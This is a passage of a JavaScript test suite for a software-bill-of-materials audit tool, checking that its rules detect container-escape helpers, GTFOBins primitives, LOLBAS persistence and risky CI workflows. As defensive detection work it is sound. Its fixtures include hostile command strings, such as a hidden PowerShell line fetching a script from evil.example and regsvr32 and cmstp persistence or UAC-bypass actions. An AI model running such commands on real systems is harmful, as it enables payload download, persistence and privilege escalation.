          { name: "cdx:gtfobins:functions", value: "shell,command,upload" },
          { name: "cdx:gtfobins:contexts", value: "unprivileged,sudo,suid" },
          {
            name: "cdx:gtfobins:riskTags",
            value: "data-exfiltration,lateral-movement,privilege-escalation",
          },
          {
            name: "cdx:gtfobins:reference",
            value: "https://gtfobins.github.io/gtfobins/bash/",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect setuid GTFOBins primitive");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect privileged container-escape helper (CTR-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-002");
    assert.ok(rule, "CTR-002 rule should exist");

    const bom = makeBom([
      {
        type: "file",
        name: "docker",
        version: "",
        description: "",
        purl: "pkg:generic/docker",
        "bom-ref": "pkg:generic/docker",
        properties: [
          { name: "internal:SrcFile", value: "/usr/bin/docker" },
          { name: "cdx:gtfobins:matched", value: "true" },
          { name: "cdx:gtfobins:name", value: "docker" },
          { name: "cdx:gtfobins:functions", value: "shell,command" },
          {
            name: "cdx:gtfobins:privilegedContexts",
            value: "capabilities",
          },
          { name: "cdx:gtfobins:riskTags", value: "container-escape" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect privileged escape helper");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect privileged GTFOBins exfiltration primitive (CTR-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-004");
    assert.ok(rule, "CTR-004 rule should exist");

    const bom = makeBom([
      {
        type: "file",
        name: "bash",
        version: "",
        description: "",
        purl: "pkg:generic/bash",
        "bom-ref": "pkg:generic/bash",
        properties: [
          { name: "internal:SrcFile", value: "/usr/bin/bash" },
          { name: "internal:has_setgid", value: "true" },
          { name: "cdx:gtfobins:matched", value: "true" },
          { name: "cdx:gtfobins:name", value: "bash" },
          { name: "cdx:gtfobins:functions", value: "shell,file-read,upload" },
          { name: "cdx:gtfobins:privilegedContexts", value: "suid" },
          {
            name: "cdx:gtfobins:riskTags",
            value: "data-exfiltration,privilege-escalation",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect privileged GTFOBins exfiltration helper",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect privileged GTFOBins library-load primitive (CTR-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-003");
    assert.ok(rule, "CTR-003 rule should exist");

    const bom = makeBom([
      {
        type: "file",
        name: "bash",
        version: "",
        description: "",
        purl: "pkg:generic/bash",
        "bom-ref": "pkg:generic/bash",
        properties: [
          { name: "internal:SrcFile", value: "/bin/bash" },
          { name: "cdx:gtfobins:matched", value: "true" },
          { name: "cdx:gtfobins:name", value: "bash" },
          {
            name: "cdx:gtfobins:functions",
            value: "shell,library-load,privilege-escalation",
          },
          {
            name: "cdx:gtfobins:privilegedContexts",
            value: "sudo,suid",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect privileged GTFOBins library-load helper",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect mutable-path GTFOBins remote execution helper (CTR-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-005");
    assert.ok(rule, "CTR-005 rule should exist");

    const bom = makeBom([
      {
        type: "file",
        name: "bash",
        version: "",
        description: "",
        purl: "pkg:generic/bash",
        "bom-ref": "pkg:generic/bash",
        properties: [
          { name: "internal:SrcFile", value: "/usr/local/bin/bash" },
          { name: "cdx:gtfobins:matched", value: "true" },
          { name: "cdx:gtfobins:name", value: "bash" },
          { name: "cdx:gtfobins:functions", value: "shell,upload,download" },
          {
            name: "cdx:gtfobins:riskTags",
            value: "data-exfiltration,lateral-movement",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect mutable-path GTFOBins helper",
    );
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect dedicated offensive container toolkits (CTR-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-006");
    assert.ok(rule, "CTR-006 rule should exist");

    const bom = makeBom([
      {
        type: "file",
        name: "deepce",
        version: "",
        description: "",
        purl: "pkg:generic/deepce",
        "bom-ref": "pkg:generic/deepce",
        properties: [
          { name: "internal:SrcFile", value: "/usr/local/bin/deepce" },
          { name: "cdx:container:matched", value: "true" },
          { name: "cdx:container:name", value: "deepce" },
          { name: "cdx:container:offenseTools", value: "deepce" },
          {
            name: "cdx:container:riskTags",
            value: "container-escape,credential-access,offensive-toolkit",
          },
          {
            name: "cdx:container:attackTechniques",
            value: "T1552.007,T1611,T1613",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect offensive toolkit presence");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect seccomp-sensitive namespace escape helpers (CTR-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-007");
    assert.ok(rule, "CTR-007 rule should exist");

    const bom = makeBom([
      {
        type: "file",
        name: "nsenter",
        version: "",
        description: "",
        purl: "pkg:generic/nsenter",
        "bom-ref": "pkg:generic/nsenter",
        properties: [
          { name: "internal:SrcFile", value: "/usr/bin/nsenter" },
          { name: "cdx:container:matched", value: "true" },
          { name: "cdx:container:name", value: "nsenter" },
          { name: "cdx:container:offenseTools", value: "cdk,deepce" },
          {
            name: "cdx:container:riskTags",
            value: "container-escape,namespace-escape",
          },
          {
            name: "cdx:container:seccompBlockedSyscalls",
            value: "ptrace,setns,unshare",
          },
          { name: "cdx:container:seccompProfile", value: "docker-default" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect seccomp-sensitive escape helper",
    );
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect container dependency using mutable latest tag (CTR-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-008");
    assert.ok(rule, "CTR-008 rule should exist");

    const bom = makeBom([
      {
        type: "container",
        name: "ubuntu",
        version: "latest",
        purl: "pkg:oci/ubuntu@latest",
        "bom-ref": "pkg:oci/ubuntu@latest",
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect container dependency using latest tag",
    );
    assert.strictEqual(findings[0].severity, "medium");
  });

  // CTR-009/CTR-010 evaluate `$hasSbom`/`$hasSignedSbom`, which probe a live OCI
  // registry (getBomWithOras) from inside JSONata. On network-restricted CI
  // runners the probe still exceeds the 5s JSONata evaluation budget (the
  // per-request timeouts help but the runner can blackhole the connection past
  // the budget), yielding no findings and flaky failures. Skipped to keep CI
  // deterministic; run locally with network access to validate registry
  // integration. The registry-probe timeout plumbing itself is covered by the
  // httpClient/oci unit tests.
  it.skip("should detect container dependency lacking attached SBOM (CTR-009)", async () => {
    const prev = process.env.CDXGEN_OCI_TIMEOUT_MS;
    process.env.CDXGEN_OCI_TIMEOUT_MS = "1500";
    try {
      const rules = await builtInRules();
      const rule = rules.find((r) => r.id === "CTR-009");
      assert.ok(rule, "CTR-009 rule should exist");

      // Point at ghcr.io (responds faster than docker.io for missing images).
      const bom = makeBom([
        {
          type: "container",
          name: "dummy-nonexistent-image",
          version: "1.0.0",
          purl: "pkg:oci/dummy-nonexistent-image@1.0.0?repository_url=ghcr.io/cdxgen/dummy-nonexistent-image",
          "bom-ref":
            "pkg:oci/dummy-nonexistent-image@1.0.0?repository_url=ghcr.io/cdxgen/dummy-nonexistent-image",
        },
      ]);

      const findings = await evaluateRule(rule, bom);
      assert.ok(
        findings.length > 0,
        "Should detect container dependency lacking attached SBOM",
      );
      assert.strictEqual(findings[0].severity, "medium");
    } finally {
      if (prev === undefined) {
        delete process.env.CDXGEN_OCI_TIMEOUT_MS;
      } else {
        process.env.CDXGEN_OCI_TIMEOUT_MS = prev;
      }
    }
  });

  it.skip("should detect container dependency lacking signed SBOM (CTR-010)", async () => {
    const prev = process.env.CDXGEN_OCI_TIMEOUT_MS;
    process.env.CDXGEN_OCI_TIMEOUT_MS = "1500";
    try {
      const rules = await builtInRules();
      const rule = rules.find((r) => r.id === "CTR-010");
      assert.ok(rule, "CTR-010 rule should exist");

      // Point at ghcr.io (responds faster than docker.io for missing images).
      const bom = makeBom([
        {
          type: "container",
          name: "dummy-nonexistent-image-unsigned",
          version: "1.0.0",
          purl: "pkg:oci/dummy-nonexistent-image-unsigned@1.0.0?repository_url=ghcr.io/cdxgen/dummy-nonexistent-image-unsigned",
          "bom-ref":
            "pkg:oci/dummy-nonexistent-image-unsigned@1.0.0?repository_url=ghcr.io/cdxgen/dummy-nonexistent-image-unsigned",
        },
      ]);

      const findings = await evaluateRule(rule, bom);
      assert.strictEqual(
        findings.length,
        0,
        "Should not trigger signed SBOM rule if hasSbom is false",
      );
    } finally {
      if (prev === undefined) {
        delete process.env.CDXGEN_OCI_TIMEOUT_MS;
      } else {
        process.env.CDXGEN_OCI_TIMEOUT_MS = prev;
      }
    }
  });

  await it("should detect privileged listener exposed on all interfaces (OBOM-LNX-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-006");
    assert.ok(rule, "OBOM-LNX-006 rule should exist");

    const bom = makeBom([
      {
        type: "application",
        name: "cockpit-ws",
        version: "9090",
        description: "",
        purl: "pkg:swid/cockpit-ws@9090",
        "bom-ref": "pkg:swid/cockpit-ws@9090",
        properties: [
          { name: "cdx:osquery:category", value: "privileged_listening_ports" },
          { name: "account", value: "root" },
          { name: "address", value: "0.0.0.0" },
          { name: "port", value: "9090" },
          { name: "path", value: "/usr/libexec/cockpit-ws" },
          { name: "service_unit", value: "cockpit.service" },
          { name: "package_source_hint", value: "system-package-path" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect privileged listener risk");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect hidden suspicious Windows scheduled task (OBOM-WIN-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-004");
    assert.ok(rule, "OBOM-WIN-004 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "WindowsUpdateTask",
        version: "",
        description: "",
        purl: "pkg:swid/windows-task",
        "bom-ref": "pkg:swid/windows-task",
        properties: [
          { name: "cdx:osquery:category", value: "scheduled_tasks" },
          { name: "enabled", value: "1" },
          { name: "hidden", value: "1" },
          { name: "path", value: "C:\\Users\\Public\\Temp\\u.exe" },
          {
            name: "action",
            value: "powershell -enc SQBFAFgAIAAoAEkAbgB2AG8AawBlACkA",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect suspicious hidden task");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect auto-start service in user-writable path (OBOM-WIN-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-005");
    assert.ok(rule, "OBOM-WIN-005 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "EvilAutoStartService",
        version: "",
        description: "",
        purl: "pkg:swid/windows-service-evil",
        "bom-ref": "pkg:swid/windows-service-evil",
        properties: [
          { name: "cdx:osquery:category", value: "services_snapshot" },
          { name: "start_type", value: "AUTO_START" },
          {
            name: "path",
            value:
              "C:\\Users\\Public\\AppData\\Roaming\\Microsoft\\Windows\\evil.exe",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect auto-start service risk");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect Windows persistence surfaces referencing LOLBAS (OBOM-WIN-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-006");
    assert.ok(rule, "OBOM-WIN-006 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
        version: "",
        description: "powershell.exe -nop -w hidden -enc AAAA",
        purl: "pkg:swid/windows-run-key-lolbas",
        "bom-ref": "pkg:swid/windows-run-key-lolbas",
        properties: [
          { name: "cdx:osquery:category", value: "windows_run_keys" },
          { name: "cdx:lolbas:matched", value: "true" },
          { name: "cdx:lolbas:names", value: "powershell.exe" },
          {
            name: "cdx:lolbas:functions",
            value: "command,download,script-execution,shell,upload",
          },
          { name: "cdx:lolbas:matchFields", value: "description" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect LOLBAS persistence surface");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should flag scheduled tasks that invoke LOLBAS helpers even when they live under managed Windows namespaces (OBOM-WIN-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-006");
    assert.ok(rule, "OBOM-WIN-006 rule should exist");
    const row = {
      action:
        "%windir%\\system32\\rundll32.exe Windows.Storage.ApplicationData.dll,CleanupTemporaryState",
      enabled: "0",
      hidden: "0",
      path: "\\Microsoft\\Windows\\applicationdata\\CleanupTemporaryState",
    };

    const bom = makeBom([
      {
        type: "data",
        name: "CleanupTemporaryState",
        version: "",
        description: "",
        "bom-ref": "osquery:scheduled_tasks:data:CleanupTemporaryState@unknown",
        properties: [
          { name: "cdx:osquery:category", value: "scheduled_tasks" },
          ...createLolbasProperties("scheduled_tasks", row),
          { name: "path", value: row.path },
          { name: "action", value: row.action },
          { name: "enabled", value: row.enabled },
          { name: "hidden", value: row.hidden },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.match(findings[0].message, /CleanupTemporaryState|rundll32\.exe/);
  });

  await it("should ignore Windows services whose descriptions merely mention PowerShell or cmd tooling (OBOM-WIN-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-006");
    assert.ok(rule, "OBOM-WIN-006 rule should exist");
    const row = {
      description:
        "Windows Remote Management can be configured with winrm.cmd and queried from PowerShell.",
      display_name: "Windows Remote Management",
      module_path: "C:\\Windows\\System32\\WsmSvc.dll",
      path: "C:\\Windows\\System32\\svchost.exe -k NetworkService -p",
    };

    const bom = makeBom([
      {
        type: "data",
        name: "WinRM",
        version: "4012",
        description: row.description,
        "bom-ref": "osquery:services_snapshot:data:WinRM@4012",
        properties: [
          { name: "cdx:osquery:category", value: "services_snapshot" },
          ...createLolbasProperties("services_snapshot", row),
          { name: "path", value: row.path },
          { name: "module_path", value: row.module_path },
          { name: "start_type", value: "AUTO_START" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should keep suspicious Windows services that launch LOLBAS from user-controlled paths (OBOM-WIN-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-006");
    assert.ok(rule, "OBOM-WIN-006 rule should exist");
    const row = {
      path: "C:\\Users\\Public\\evil\\powershell.exe -enc AAAA",
    };

    const bom = makeBom([
      {
        type: "data",
        name: "EvilService",
        version: "1234",
        description: "",
        "bom-ref": "osquery:services_snapshot:data:EvilService@1234",
        properties: [
          { name: "cdx:osquery:category", value: "services_snapshot" },
          ...createLolbasProperties("services_snapshot", row),
          { name: "path", value: row.path },
          { name: "start_type", value: "AUTO_START" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.match(findings[0].message, /EvilService|powershell\.exe/);
  });

  await it("should detect WMI or AppCompat LOLBAS persistence (OBOM-WIN-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-007");
    assert.ok(rule, "OBOM-WIN-007 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "CommandLineEventConsumerBad",
        version: "",
        description: "",
        purl: "pkg:swid/windows-wmi-lolbas",
        "bom-ref": "pkg:swid/windows-wmi-lolbas",
        properties: [
          { name: "cdx:osquery:category", value: "wmi_cli_event_consumers" },
          { name: "cdx:lolbas:matched", value: "true" },
          { name: "cdx:lolbas:names", value: "regsvr32.exe" },
          {
            name: "cdx:lolbas:functions",
            value: "library-load,proxy-execution,script-execution",
          },
          {
            name: "command_line_template",
            value: "regsvr32.exe /s scrobj.dll",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect LOLBAS WMI persistence");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect network-capable LOLBAS in startup or process activity (OBOM-WIN-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-008");
    assert.ok(rule, "OBOM-WIN-008 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "SuspiciousPowerShell",
        version: "",
        description: "",
        purl: "pkg:swid/windows-process-lolbas",
        "bom-ref": "pkg:swid/windows-process-lolbas",
        properties: [
          { name: "cdx:osquery:category", value: "processes" },
          { name: "cdx:lolbas:matched", value: "true" },
          { name: "cdx:lolbas:names", value: "powershell.exe" },
          {
            name: "cdx:lolbas:functions",
            value: "command,download,script-execution,shell,upload",
          },
          {
            name: "cmdline",
            value:
              "powershell.exe -nop -w hidden -enc AAAA; iwr https://evil.example/a.ps1",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect network-capable LOLBAS");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect network-facing LOLBAS listeners (OBOM-WIN-009)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-009");
    assert.ok(rule, "OBOM-WIN-009 rule should exist");

    const bom = makeBom([
      {
        type: "application",
        name: "powershell.exe",
        version: "9001",
        description: "",
        purl: "pkg:swid/powershell.exe@9001",
        "bom-ref": "pkg:swid/powershell.exe@9001",
        properties: [
          { name: "cdx:osquery:category", value: "listening_ports" },
          { name: "cdx:lolbas:matched", value: "true" },
          { name: "cdx:lolbas:names", value: "powershell.exe" },
          {
            name: "cdx:lolbas:functions",
            value: "command,download,script-execution,shell,upload",
          },
          { name: "address", value: "0.0.0.0" },
          { name: "port", value: "9001" },
          {
            name: "cmdline",
            value: "powershell.exe -nop -w hidden -enc AAAA",
          },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect network-facing LOLBAS");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect UAC-bypass-capable LOLBAS persistence (OBOM-WIN-010)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-010");
    assert.ok(rule, "OBOM-WIN-010 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "BadTask",
        version: "",
        description: "",
        purl: "pkg:swid/windows-task-uac-lolbas",
        "bom-ref": "pkg:swid/windows-task-uac-lolbas",
        properties: [
          { name: "cdx:osquery:category", value: "scheduled_tasks" },
          { name: "cdx:lolbas:matched", value: "true" },
          { name: "cdx:lolbas:names", value: "cmstp.exe" },
          { name: "cdx:lolbas:contexts", value: "admin,uac-bypass,user" },
          { name: "action", value: "cmstp.exe /s payload.inf" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect UAC-bypass LOLBAS");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect launchd override disabling Apple service (OBOM-MAC-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-004");
    assert.ok(rule, "OBOM-MAC-004 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "com.apple.some-security-service",
        version: "",
        description: "",
        purl: "pkg:swid/launchd-override",
        "bom-ref": "pkg:swid/launchd-override",
        properties: [
          { name: "cdx:osquery:category", value: "launchd_overrides" },
          { name: "label", value: "com.apple.some-security-service" },
          { name: "key", value: "Disabled" },
          { name: "value", value: "1" },
          { name: "uid", value: "0" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect disabled Apple launchd label",
    );
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should evaluate rule variables once and bind them in every expression", async () => {
    const rule = {
      id: "TEST-VARIABLES",
      severity: "low",
      category: "test",
      variables: {
        flagged: "components[$prop($, 'flagged') = 'true']",
        flaggedNames: "$flagged.name",
      },
      condition: "$count($flagged) > 1 ? components[name = 'app']",
      message: "{{ name }} ships with {{ $count($flagged) }} flagged packages",
      location: '{ "first": $flaggedNames[0] }',
      evidence: '{ "flagged": $flaggedNames }',
    };
    const bom = makeBom([
      makeComponent("app", "1.0.0", []),
      makeComponent("a", "1.0.0", [["flagged", "true"]]),
      makeComponent("b", "1.0.0", [["flagged", "true"]]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(
      findings[0].message,
      "app ships with 2 flagged packages",
    );
    assert.strictEqual(findings[0].location.first, "a");
    assert.deepStrictEqual([...findings[0].evidence.flagged], ["a", "b"]);
  });
});

await describe("evaluateRules", async () => {
  await it("forwards injected helpers to each rule (hermetic, no registry)", async () => {
    // `getBomWithOras` is injected from a layer above stages and reaches
    // JSONata's $hasSbom/$hasSignedSbom through the options bag. evaluateRules
    // once accepted `options` and dropped it on the way to evaluateRule, which
    // silently made every registry-probing rule evaluate to false.
    const rules = await builtInRules();
    const ctr = rules.filter((r) => ["CTR-009", "CTR-010"].includes(r.id));
    assert.ok(ctr.length > 0, "registry-probing rules should exist");
    let calls = 0;
    const getBomWithOras = async () => {
      calls++;
      return undefined;
    };
    const bom = makeBom([
      {
        type: "container",
        name: "probe-image",
        version: "1.0.0",
        purl: "pkg:oci/probe-image@1.0.0?repository_url=ghcr.io/cdxgen/probe-image",
        "bom-ref":
          "pkg:oci/probe-image@1.0.0?repository_url=ghcr.io/cdxgen/probe-image",
      },
    ]);
    await evaluateRules(ctr, bom, { getBomWithOras });
    assert.ok(calls > 0, "injected getBomWithOras should have been invoked");
  });

  await it("should sort findings by severity (high before medium before low)", async () => {
    const rules = await builtInRules();
    const bom = makeBom([
      makeComponent("actions/checkout", "v3", [
        ["cdx:github:action:isShaPinned", "false"],
        ["cdx:github:workflow:hasWritePermissions", "true"],
        ["cdx:github:action:uses", "actions/checkout@v3"],
        ["cdx:github:action:versionPinningType", "tag"],
      ]),
      makeComponent("deprecated-go-mod", "1.0.0", [
        ["cdx:go:deprecated", "use other-module instead"],
      ]),
    ]);

    const findings = await evaluateRules(rules, bom);
    if (findings.length >= 2) {
      const severityOrder = { critical: 0, high: 1, medium: 2, low: 3 };
      for (let i = 1; i < findings.length; i++) {
        const prev = severityOrder[findings[i - 1].severity] ?? 4;
        const curr = severityOrder[findings[i].severity] ?? 4;
        assert.ok(
          prev <= curr,
          `Finding ${i - 1} severity (${findings[i - 1].severity}) should be >= severity of finding ${i} (${findings[i].severity})`,
        );
      }
    }
  });

  await it("should detect weakened macOS Gatekeeper posture (OBOM-MAC-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-005");
    assert.ok(rule, "OBOM-MAC-005 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "gatekeeper",
        version: "",
        description: "94",
        purl: "pkg:swid/gatekeeper",
        "bom-ref": "pkg:swid/gatekeeper",
        properties: [
          { name: "cdx:osquery:category", value: "gatekeeper" },
          { name: "assessments_enabled", value: "0" },
          { name: "dev_id_enabled", value: "1" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect weakened Gatekeeper");
    assert.strictEqual(findings[0].severity, "high");
  });
});

await describe("auditBom", async () => {
  await it("should run audit and return findings", async () => {
    const bom = makeBom([
      makeComponent("actions/setup-node", "v3", [
        ["cdx:github:action:isShaPinned", "false"],
        ["cdx:github:workflow:hasWritePermissions", "true"],
        ["cdx:github:action:uses", "actions/setup-node@v3"],
        ["cdx:github:action:versionPinningType", "tag"],
      ]),
    ]);

    const findings = await auditBom(bom, {});
    assert.ok(findings.length > 0, "Should find at least one issue");
  });

  await it("should return empty array for null bom", async () => {
    const findings = await auditBom(null, {});
    assert.deepStrictEqual(findings, []);
  });

  await it("should filter by category", async () => {
    const bom = makeBom([
      makeComponent("actions/setup-node", "v3", [
        ["cdx:github:action:isShaPinned", "false"],
        ["cdx:github:workflow:hasWritePermissions", "true"],
        ["cdx:github:action:uses", "actions/setup-node@v3"],
        ["cdx:github:action:versionPinningType", "tag"],
      ]),
      makeComponent("sketchy-pkg", "1.0.0", [
        ["cdx:npm:hasInstallScript", "true"],
        ["cdx:npm:isRegistryDependency", "false"],
      ]),
    ]);

    const ciOnly = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    for (const f of ciOnly) {
      assert.strictEqual(f.category, "ci-permission");
    }
  });

  await it("expands the ai-inventory category alias", async () => {
    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "agent-guide",
          version: "latest",
          "bom-ref": "file:/repo/AGENTS.md",
          properties: [
            { name: "internal:SrcFile", value: "/repo/AGENTS.md" },
            { name: "cdx:agent:inventorySource", value: "agent-file" },
            { name: "cdx:file:kind", value: "agent-instructions" },
            {
              name: "cdx:agent:hasNonOfficialMcpReference",
              value: "true",
            },
            { name: "cdx:agent:mcpPackageRefs", value: "@acme/mcp-server" },
          ],
        },
      ],
      [
        {
          "bom-ref": "urn:service:mcp:demo:1",
          group: "mcp",
          name: "demo-server",
          authenticated: false,
          endpoints: ["https://mcp.example.com/mcp"],
          properties: [
            { name: "cdx:mcp:transport", value: "streamable-http" },
            { name: "cdx:mcp:serviceType", value: "inferred-endpoint" },
            { name: "cdx:mcp:inventorySource", value: "agent-file" },
            { name: "cdx:mcp:toolCount", value: "1" },
            { name: "cdx:mcp:officialSdk", value: "false" },
          ],
        },
      ],
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "ai-inventory",
    });
    assert.ok(findings.some((finding) => finding.category === "ai-agent"));
    assert.ok(findings.some((finding) => finding.category === "mcp-server"));
  });

  await it("rejects unknown audit categories with valid choices", async () => {
    await assert.rejects(
      auditBom(makeBom([]), {
        bomAuditCategories: "unknown-category",
      }),
      /Unknown BOM audit category: unknown-category\. Valid categories: .*ai-inventory \(alias for ai-agent,mcp-server\).*ci-permission.*mcp-server/,
    );
  });

  await it("should filter by minimum severity", async () => {
    const bom = makeBom([
      makeComponent("actions/setup-node", "v3", [
        ["cdx:github:action:isShaPinned", "false"],
        ["cdx:github:workflow:hasWritePermissions", "true"],
        ["cdx:github:action:uses", "actions/setup-node@v3"],
        ["cdx:github:action:versionPinningType", "tag"],
      ]),
    ]);

    const highOnly = await auditBom(bom, {
      bomAuditMinSeverity: "high",
    });
    for (const f of highOnly) {
      assert.strictEqual(f.severity, "high");
    }
  });

  await it("reports active dry-run support counts for package-integrity rules", async () => {
    const summary = await getBomAuditDryRunSupportSummary({
      bomAuditCategories: "package-integrity",
    });
    assert.deepStrictEqual(summary, {
      fullCount: 15,
      noCount: 15,
      partialCount: 1,
      totalRules: 31,
    });
    assert.match(
      formatDryRunSupportSummary(summary),
      /15 rule\(s\) do not support dry-run, 1 rule\(s\) have partial dry-run support, 31 active rule\(s\) total/,
    );
  });

  await it("does not flag CI-006 for a safe content-addressed PR cache workflow", async () => {
    const bom = makeBomFromWorkflowFixture("cache-pull-request.yml");

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      !findings.some((finding) => finding.ruleId === "CI-006"),
      "safe PR cache workflow should not trigger CI-006",
    );
  });

  await it("flags CI-006 for a risky PR cache workflow", async () => {
    const bom = makeBomFromWorkflowFixture("risk-cache-poisoning.yml");

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      findings.some((finding) => finding.ruleId === "CI-006"),
      "risky PR cache workflow should trigger CI-006",
    );
  });

  await it("does not flag high-risk-trigger rules for a safe push workflow", async () => {
    const bom = makeBomFromWorkflowFixture("trigger-safe-push.yml");

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      !findings.some((finding) =>
        ["CI-004", "CI-008", "CI-013"].includes(finding.ruleId),
      ),
      "safe push workflow should not trigger high-risk-trigger rules",
    );
  });

  await it("preserves workflow_call producer metadata without triggering unrelated CI findings", async () => {
    const bom = makeBomFromWorkflowFixture("workflow-call-producer-safe.yml");

    const workflow = bom.formulation[0].workflows[0];
    const workflowProps = workflow.properties || [];
    assert.ok(
      workflowProps.some(
        (prop) =>
          prop.name === "cdx:github:workflow:hasWorkflowCallTrigger" &&
          prop.value === "true",
      ),
    );
    assert.ok(
      workflowProps.some(
        (prop) =>
          prop.name === "cdx:github:workflow:workflowCallInputs" &&
          prop.value === "target",
      ),
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      !findings.some((finding) => finding.ruleId === "CI-011"),
      "producer-side reusable workflow metadata should not be confused with external reusable workflow invocation",
    );
    assert.ok(
      !findings.some((finding) =>
        ["CI-016", "CI-017"].includes(finding.ruleId),
      ),
      "safe workflow_call producer should not trigger privileged producer rules",
    );
  });

  await it("flags risky workflow_call producers with privileged producer rules", async () => {
    const bom = makeBomFromWorkflowFixture("workflow-call-producer-risky.yml");

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      findings.some((finding) => finding.ruleId === "CI-016"),
      "risky workflow_call producer should trigger CI-016",
    );
